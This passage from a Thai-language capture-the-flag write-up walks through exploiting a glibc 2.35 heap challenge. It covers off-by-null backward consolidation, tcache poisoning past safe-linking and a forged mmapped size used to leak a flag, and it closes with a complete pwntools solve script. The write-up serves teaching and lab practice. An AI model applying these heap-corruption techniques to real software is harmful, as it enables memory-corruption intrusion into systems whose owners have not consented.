| `1634` | `fd->bk` และ `bk->fd` ต้องเป็น `F` | ให้ `fd` กับ `bk` ชี้กลับมาที่ `F` เอง ตรงนี้แหละที่ต้องใช้ leak |

```python
edit(4, p64(0) + p64(0x111) + p64(F) + p64(F) + b"0" * 0xd0)
edit(5, b"X" * 0x10 + p64(0x110))
free(6)                         # F + C กลายเป็น chunk 0x610 ที่ทับ B
```
```heap
id: d34d-fake
title: free(C) ให้ไปรวมกับ F
allocator: glibc 2.35
caption: ต่อจากขั้นที่ 2 `C` ไม่มี flag `P` แล้ว แต่ `prev_size` ยังเป็น `"X"` ที่ใช้ยิง
code: above
line: none
focus: 0x55555555bab0
0x55555555b990 | 0x0 | 0x101
0x55555555b9a0 | 0x4141414141414141 | 0x4141414141414141
0x55555555b9b0 | 0x4141414141414141 | 0x4141414141414141
0x55555555ba90 | 0x6161616161616100 | 0x21
0x55555555baa0 | 0x5858585858585858 | 0x5858585858585858
0x55555555bab0 | 0x5858585858585858 | 0x500
0x55555555bac0 | 0x4343434343434343 | 0x4343434343434343
0x55555555bfb0 | 0x0 | 0x21
0x55555555bfc0 | 0x6767676767676767 | 0x6767676767676767
chunk A @ 0x55555555b990: used | index 4
chunk B @ 0x55555555ba90: used | index 5
chunk C @ 0x55555555bab0: used | index 6
chunk G2 @ 0x55555555bfb0: used | index 7
--- `edit(4)` วาง `F` ไว้ที่ต้น data ของ `A` โดย `fd` กับ `bk` ชี้กลับมาที่ตัวเอง
line: 1
focus: 0x55555555b9b0
0x55555555b9a0 | 0x0 | 0x111 #gold
0x55555555b9b0 | 0x55555555b9a0 #gold | 0x55555555b9a0 #gold
chunk F @ 0x55555555b9a0: fake | อยู่ใน data ของ A
--- `edit(5)` เขียน `prev_size` ของ `C` เป็น `0x110` ถอยจาก `C` แล้วจะเจอ `F` พอดี
line: 2
focus: 0x55555555bab0
0x55555555b9a0 | 0x0 | 0x111 #none
0x55555555b9b0 | 0x55555555b9a0 #none | 0x55555555b9a0 #none
0x55555555bab0 | 0x110 #gold | 0x500
--- `free(6)` ผ่านทุก check แล้วรวม `F` กับ `C` เป็นก้อนเดียวขนาด `0x110 + 0x500 = 0x610`
line: 3
focus: 0x55555555b9a8
0x55555555b9a0 | 0x0 | 0x611 #green
0x55555555b9b0 | 0x155555503ce0 | 0x155555503ce0
0x55555555bab0 | 0x110 #none | 0x500
0x55555555bfb0 | 0x610 #gold | 0x20 #gold
chunk F @ 0x55555555b9a0: unsorted | ทับ B อยู่
chunk C: gone
```

ดู `B` ในขั้นสุดท้ายครับ เรายังถือ pointer ของมันอยู่ที่ index `5` และไม่เคย `free` แต่มันไปอยู่ **ข้างใน** chunk ว่างก้อนใหญ่แล้ว ขอ chunk ใหม่จากก้อนนี้เมื่อไหร่ ก็จะได้ chunk ที่เขียนทับ `B` ได้

## ขั้นที่ 4: Tcache poisoning

`tcache` คือ `linked list` ของ chunk ที่ `free` แล้ว แยกตามขนาด แต่ละตัวเก็บ `next` ไว้ที่ 8 byte แรกของ data ชี้ไปหาตัวถัดไป \
`malloc` จะหยิบตัวหัวแถวออกไปแล้วเลื่อนหัวแถวไปตาม `next` ถ้าเราแก้ `next` ได้ `malloc` ครั้งถัดไปก็จะคืน address ที่เราเลือก

เริ่มจาก `free(B)` แล้วเอา chunk ใหม่มาทับมัน

```python
free(0)                         # tcache 0x20: P
free(5)                         # tcache 0x20: B -> P
alloc(8, b"O" * 0x100)          # O ทับ B ทั้งก้อน
```
```heap
id: d34d-overlap
title: O ทับ B
allocator: glibc 2.35
caption: ต่อจากขั้นที่ 3 `P` กับ `B` ยังถูกใช้งานอยู่ทั้งคู่
code: above
line: none
focus: 0x55555555b9a8
0x55555555b470 | 0x1555555000c0 | 0x21
0x55555555b480 | 0x155555500061 | 0x155555504110
0x55555555b990 | 0x0 | 0x101
0x55555555b9a0 | 0x0 | 0x611
0x55555555b9b0 | 0x155555503ce0 | 0x155555503ce0
0x55555555ba90 | 0x6161616161616100 | 0x21
0x55555555baa0 | 0x5858585858585858 | 0x5858585858585858
0x55555555bab0 | 0x110 | 0x500
0x55555555bac0 | 0x4343434343434343 | 0x4343434343434343
0x55555555bfb0 | 0x610 | 0x20
chunk P @ 0x55555555b470: used | index 0
chunk A @ 0x55555555b990: used | index 4
chunk F @ 0x55555555b9a0: unsorted | chunk ว่าง
chunk B @ 0x55555555ba90: used size 0x20 | index 5
chunk G2 @ 0x55555555bfb0: used | index 7
--- `free(0)` ส่ง `P` เข้า tcache เป็นตัวแรก `next` ถอดแล้วได้ `0` คือไม่มีตัวถัดไป
line: 1
focus: 0x55555555b480
0x55555555b480 | 0x55555555b | 0x1ffc0bb7d27595f6
chunk P: tcache
--- `free(5)` ส่ง `B` ไปอยู่หัวแถว `next` ของ `B` ชี้ไปหา `P`
line: 2
focus: 0x55555555baa0
0x55555555baa0 | 0x55500000e1db | 0x1ffc0bb7d27595f6
chunk B: tcache
--- `alloc(8)` ตัด `0x110` มาจากหัวของก้อนว่าง ตัว `O` ทับทั้ง header และ `next` ของ `B`
line: 3
focus: 0x55555555baa0
0x55555555b9a0 | 0x0 | 0x111
0x55555555b9b0 | 0x4f4f4f4f4f4f4f4f | 0x4f4f4f4f4f4f4f4f
0x55555555ba90 | 0x4f4f4f4f4f4f4f4f #red | 0x4f4f4f4f4f4f4f4f #red
0x55555555baa0 | 0x4f4f4f4f4f4f4f4f #red | 0x4f4f4f4f4f4f4f4f #red
0x55555555bab0 | 0x100 | 0x501
0x55555555bac0 | 0x155555503ce0 | 0x155555503ce0
0x55555555bfb0 | 0x500 | 0x20
chunk F: gone
chunk O @ 0x55555555b9a0: used | index 8 แก้ได้ทุก byte ของ B
chunk rest @ 0x55555555bab0: unsorted | ส่วนที่เหลือ
```

ที่ต้อง `free(0)` ด้วย เพราะ `malloc` หยิบจาก tcache ก็ต่อเมื่อ `count` มากกว่า `0` ครับ ถ้ามี `B` ตัวเดียว หยิบ `B` ไปแล้ว `count` จะเหลือ `0` ต่อให้ `next` ชี้ไปที่เป้าหมาย `malloc` ก็ไม่ไปหยิบมาให้

ทีนี้ก็ `edit(8)` เขียน `next` ของ `B` ได้แล้ว แต่ตั้งแต่ glibc `2.32` มี **safe-linking** ค่าที่เก็บไม่ใช่ address ตรง ๆ แต่ `XOR` กับ address ของช่อง `next` เองที่เลื่อนขวาไป 12 bit

```c title="malloc/malloc.c" startLineNumber=349
#define PROTECT_PTR(pos, ptr) \
  ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))
```

เรารู้ address ของ `B` จาก leak แล้ว เลยคำนวณเองได้ `(0x55555555baa0 >> 12) ^ 0xDEADBEEF000 = 0xdef8ebba55b`

```python
def poison(dst):
    edit(8, b"\x00" * 0xe8 + p64(0x21) + p64((B_user >> 12) ^ dst) + b"\x00" * 8)
```

payload ที่ส่งไปหน้าตาแบบนี้ (offset นับจาก data ของ `O`)

```payload title="edit(8, ...) ใน poison(TARGET)"
next_B = 0xdef8ebba55b
mark: 0xe8 = size ของ B
mark: 0xf0 = next ของ B
"\x00" * 0xe8 | ส่วนที่อยู่ก่อน size ของ B #dim
p64(0x21) | size ของ B ที่โดน O ทับไป ต้องเขียนคืน เพราะเดี๋ยวจะ free(B) อีกรอบ #gold
p64(next_B) | next ที่ถอด safe-linking แล้วได้ 0xDEADBEEF000 #red
"\x00" * 8 | ช่อง key #dim
```

แล้วขอ chunk ขนาด `0x20` สองครั้ง ครั้งแรกได้ `B` ครั้งที่สองได้เป้าหมาย

```python
poison(TARGET)
alloc(0, b"Q" * 0x10)           # B
alloc(5, b"Z" * 0x10)           # TARGET
```
```memory
id: d34d-poison
title: tcache ขนาด 0x20
caption: ก่อน `poison` แถวเป็น `B -> P` ช่อง `next` เก็บค่าที่ `XOR` แล้ว ลูกศรคือปลายทางจริงหลังถอด
code: above
[tcache]
bin 0x20 | 0x55555555baa0 | count = 2
[Heap]
B next | 0x55500000e1db | อยู่ที่ 0x55555555baa0
P next | 0x55555555b | ตัวสุดท้ายของแถว
[เป้าหมาย]
TARGET | 0x0 | 0xDEADBEEF000
bin 0x20 -> B next
B next -> P next
--- `poison(TARGET)` เขียน `next` ของ `B` ให้ชี้ไปที่ `0xDEADBEEF000`
line: 1
B next = 0xdef8ebba55b #red
B next -> TARGET #red
P next #dim
--- `alloc(0)` หยิบ `B` ออกไป หัวแถวเลื่อนมาเป็นเป้าหมายของเรา
line: 2
bin 0x20 = 0xdeadbeef000 | count = 1 #red
bin 0x20 -> TARGET #red
B next -> none
B next #dim
--- `alloc(5)` ได้ `0xDEADBEEF000` มาจริง ๆ ตัว `Z` ถูกเขียนลงไปที่นั่น
line: 3
TARGET = 0x5a5a5a5a5a5a5a5a #green
bin 0x20 -> none
bin 0x20 = 0xdeadbeef | count = 0 เลขที่ค้างอยู่ไม่มีใครใช้แล้ว #dim
```

> [!TIP]
> ตั้งแต่ glibc `2.32` เป้าหมายของ tcache poisoning ต้องหารด้วย `0x10` ลงตัวด้วยนะครับ ไม่งั้นจะตายที่ `malloc(): unaligned tcache chunk detected`

## ขั้นที่ 5: อ่าน flag

index `5` ชี้ไปที่ `0xDEADBEEF000` แล้ว แต่ถ้า `show(5)` เลย โปรแกรมจะพัง (SIGSEGV) ครับ เพราะ `malloc_usable_size` ต้องอ่าน `size` ที่อยู่ก่อนหน้า data 8 byte ซึ่งก็คือ `0xDEADBEEEFF8` อยู่นอก page ที่ `mmap` ไว้

เราเลยใช้ index `5` เขียน `size` ปลอมไว้ที่ต้น page แล้วทำ tcache poisoning อีกรอบให้ได้ chunk ที่ `0xDEADBEEF010` แทน header ของมันจะได้อยู่ใน page พอดี

คำถามคือจะปลอม `size` เป็นเท่าไหร่

```c title="malloc/malloc.c" startLineNumber=5122 {6,7}
static size_t
musable (void *mem)
{
  mchunkptr p = mem2chunk (mem);

  if (chunk_is_mmapped (p))
    return chunksize (p) - CHUNK_HDR_SZ;
  else if (inuse (p))
    return memsize (p);

  return 0;
}
```

chunk ปกติจะโดนเช็ค `inuse(p)` ซึ่งต้องไปอ่าน flag `P` ของ chunk **ถัดไป** แต่ถ้า `size` มี flag `M` (`IS_MMAPPED` คือ `0x2`) มันคืน `chunksize - 0x10` ให้เลยโดยไม่เช็คอะไร ผมลองมาให้แล้วครับ

| `size` ปลอม | `show` | เพราะ |
|:---|:---|:---|
| `0x801` | ไม่พิมพ์อะไรเลย | chunk ถัดไปตกในที่ว่างที่เป็น `0` ไม่มี `P` แปลว่า chunk เราไม่ได้ถูกใช้งาน |
| `0x1001` | พัง | chunk ถัดไปอยู่นอก page |
| `0x1002` | พิมพ์ `0xff0` byte | มี `M` เลยไม่เช็ค ได้ตั้งแต่ `0xDEADBEEF010` ไปจนสุด page |

```python
edit(5, b"X" * 8 + p64(0x1002)) # size ปลอม มี flag M

free(1)                         # tcache 0x20: G1
free(0)                         # tcache 0x20: B -> G1
poison(TARGET + 0x10)
alloc(0, b"Q" * 0x10)           # B
alloc(1, b"A")                  # TARGET + 0x10
data = show(1, 0x1000 - 0x10)
print(data[0x10:].split(b"\x00")[0].decode())
```
```heap
id: d34d-flag
title: อ่าน flag
allocator: glibc 2.35
caption: ต่อจากขั้นที่ 4 index `5` ชี้มาที่ต้น page แล้ว ถ้า `show(5)` ตอนนี้ จะไปอ่าน `size` ในแถวบนสุดที่ไม่มีอยู่จริง
code: above
line: none
focus: 0xdeadbeef020
0xdeadbeeeff0 | ? | ? | นอก page อ่านแล้วพัง
0xdeadbeef000 | 0x5a5a5a5a5a5a5a5a | 0x5a5a5a5a5a5a5a5a | index 5
0xdeadbeef010 | 0x0 | 0x0
0xdeadbeef020 | 0x3230325454435457 #green | 0x665f656b61667b36 #green | WTCTT2026{fake_f
0xdeadbeef030 | 0xa7d67616c #green | 0x0 | lag}
0x55555555b970 | 0x400 | 0x21
0x55555555b980 | 0x6161616161616161 | 0x6161616161616161
0x55555555ba90 | 0x0 | 0x21
0x55555555baa0 | 0x5151515151515151 | 0x5151515151515151
chunk G1 @ 0x55555555b970: used | index 1
chunk B @ 0x55555555ba90: used | index 0
--- `edit(5)` เขียน header ปลอมที่ต้น page ขนาด `0x1000` พร้อม flag `M`
line: 1
focus: 0xdeadbeef008
0xdeadbeef000 | 0x5858585858585858 | 0x1002 #gold | header ปลอม
chunk page @ 0xdeadbeef000: used | ยาวเท่า page
--- `free(1)` ส่ง `G1` เข้า tcache ให้ `count` เป็น `1` ส่วน `next` เป็นเลขที่ค้างมาจากรอบแรก ไม่มีใครใช้
line: 3
focus: 0x55555555b980
0xdeadbeef000 | 0x5858585858585858 | 0x1002 #none | header ปลอม
0x55555555b980 | 0x58bf8ebb4 | 0x1ffc0bb7d27595f6
chunk G1 @ 0x55555555b970: tcache
--- `free(0)` ส่ง `B` เข้าไปอยู่หัวแถว ชี้ไปหา `G1` `count` เป็น `2`
line: 4
focus: 0x55555555baa0
0x55555555baa0 | 0x55500000ecdb | 0x1ffc0bb7d27595f6
chunk B: tcache
--- `poison(TARGET + 0x10)` แก้ `next` ของ `B` ให้ชี้ไปที่ `0xDEADBEEF010` แทน
line: 5
focus: 0x55555555baa0
0x55555555baa0 | 0xdef8ebba54b #red | 0x0
--- `alloc(0)` หยิบ `B` ออกไป ตัวต่อไปในแถวคือ `0xDEADBEEF010`
line: 6
focus: 0x55555555baa0
0x55555555baa0 | 0x5151515151515151 #none | 0x5151515151515151
chunk B: used
--- `alloc(1, b"A")` ได้ `0xDEADBEEF010` มา เขียนแค่ `A` กับ `\0` flag เลยไม่โดนทับ
line: 7
focus: 0xdeadbeef010
0xdeadbeef010 | 0x41 | 0x0 | index 1
--- `show(1)` เชื่อ `size` ปลอม พิมพ์ออกมา `0xff0` byte flag อยู่ที่ offset `0x10`
line: 8-9
focus: 0xdeadbeef008
```
![wtctt2026 reverse engineering pwnable writeup 10](/images/posts/wtctt2026-reverse-engineering-pwnable-writeup/wtctt2026-reverse-engineering-pwnable-writeup-10.png)



```python title="solve.py"
#!/usr/bin/env python3
# largebin leak -> off-by-null backward consolidate -> tcache poison x2
import os
from pwn import *

context.arch = "amd64"
context.log_level = "debug"
TARGET = 0xDEADBEEF000

r = remote(args.HOST, int(args.PORT)) if args.REMOTE else process("./chall_patched")
# r = gdb.debug("./chall", gdbscript="""
#     #b *alloc+153
#     #b *main+894
#     c
# """)

def menu(opt, where):
    r.sendlineafter(b"> ", str(opt).encode())
    r.sendlineafter(b"where: ", str(where).encode())


def alloc(i, data):
    assert not any(c in b" \t\n\v\f\r\x00" for c in data)
    menu(1, i)
    r.sendlineafter(b"Input: \n", data)


def show(i, n):
    menu(2, i)
    return r.recvn(n)


def edit(i, data):
    menu(3, i)
    r.sendafter(b"data: ", data)


def free(i):
    menu(4, i)


"""
largebin chunk = fd_nextsize
|.....0x4f0.....||.....0x10.....|| TOP CHUNK |
                      guard

free(0) + malloc(0x20)

|...........UNSORTED............|.....0x10.....||.....0x5f0.....|| TOP CHUNK |
|heap addr(0x10).....||LARGEBIN||.....0x10.....||.....0x5f0.....|| TOP CHUNK |
       0                         1                2

# clean up
|heap addr(0x10).....||LARGEBIN||.....0x10.....|| TOP CHUNK |
       0                         1           P--^
"""
alloc(0, b"P" * 0x4f0)
alloc(1, b"a" * 0x10)
# 0x500 = 0x4F0 + 0x10 guard
free(0)
alloc(2, b"a" * 0x5f0)
alloc(0, b"a")
leak = show(0, 0x18)
P = u64(leak[0x10:0x18])
log.info(f"P  = {P:#x}")

free(2) # clean up


"""
|....0x10....||.....0x4d0.....||.....0x10.....|| TOP CHUNK |
^--P    0             3                     T--^
    [real heap look like : ]
|....0x21....||.....0x4e1.....||.....0x21.....||....0x101....||....0x21....||....0x501....||.....0x10.....|| TOP CHUNK |
^--P   0              3                     T--^     A             B              C             guard
                                         (P + 0x520)
                    
free(B) + malloc(B) = off by one on C 0x501->500
|....0x21....||.....0x4e1.....||.....0x21.....||....0x101....||....0x21....||....0x500....||.....0x10.....|| TOP CHUNK |
^--P   0              3                     T--^     A             B              C             guard

"""
alloc(3, b"R" * 0x4d0)          # drain 0x4e0 remainder

T = P + 0x520
F = T + 0x10
B_user = T + 0x110
alloc(4, b"A" * 0xf0) # A 0x100 @ T
alloc(5, b"B" * 0x10) # B 0x20 
alloc(6, b"C" * 0x4f0) # C 0x501
alloc(7, b"g" * 0x10) # guard
free(5) 

alloc(5, b"X" * 0x18)           # off-by-null: C size 0x501 -> 0x500

"""
|....0x21....||.....0x4e1.....||.....0x21.....||....0x101....||....0x21....||....0x500....||.....0x10.....|| TOP CHUNK |
^--P   0              3                     T--^     A             B              C             guard


edit(a, ...)
add fake chunk for b to check

edit(b, ...)
0x110 + one byte off -> (C |   ...   |  0x500  | -> |   0x110   |  0x500  |)


A (3. uhm Size A is 0x111 which correct [c->prev_size == 0x110|1] and A has it pointer point to it self. 
[unlink_chunk(F) : F->fd->bk == F, F->bk->fd == F]
Yea! safe_unlink passed then we going to backward consolidation!)
|   ...   | 0x101 |
|   ...   | 0x111 | (F)
|    A    |   A   |
...

B (2. ok if b freed, then A consolidated with B??? lets check for size A )
|   ...   |  0x21  |
|..................|

C (1. b will be consider as freed because of {prev_inuse = 0} then we will check for [C-prev_size = A+0x10] -> F)
|   0x110   |  0x500  |
|.....................|

"""
edit(4, p64(0) + p64(0x111) + p64(F) + p64(F) + b'0'*0xd0) # fake chunk, fd=bk=self
edit(5, b"X" * 0x10 + p64(0x110)) # C prev_size
free(6) # backward consolidate F+C


"""
|....0x101....||....0x21....||....0x500....||.....0x10.....|| TOP CHUNK |
       A              B            C
|........0x111........||....0x500....||.....0x10.....|| TOP CHUNK |
    8 (Overlapped B)              

B
|   ...   |  0x21  |    |OOOOOOOOOOOOOOOOOO|
|..................| -> |......tcache......|

"""
# tcache poison -> 0xDEADBEEF000, forge mmapped size 0x1002
free(0) # tcache 0x20: [P]
free(5) # tcache 0x20: [B, P]
alloc(8, b"O" * 0x100) # O user = T+0x20, covers B


def poison(dst):
    edit(8, b"\x00" * 0xE8 + p64(0x21) + p64((B_user >> 12) ^ dst) + b"\x00" * 8)


poison(TARGET)
alloc(0, b"Q" * 0x10)           # B
alloc(5, b"Z" * 0x10)           # TARGET
edit(5, b"X" * 8 + p64(0x1002))

# 4. second poison -> 0xDEADBEEF010, show prints chunksize-0x10 bytes
free(1)                         # count 1
free(0)                         # [B, guard]
poison(TARGET + 0x10)
alloc(0, b"Q" * 0x10)           # B
alloc(1, b"A")                  # TARGET+0x10
data = show(1, 0x1000 - 0x10)
print(data[0x10:].split(b"\x00")[0].decode())

```

以上です！

[^syscall]:https://chromium.googlesource.com/chromiumos/docs/+/master/constants/syscalls.md#x86_64-64_bit
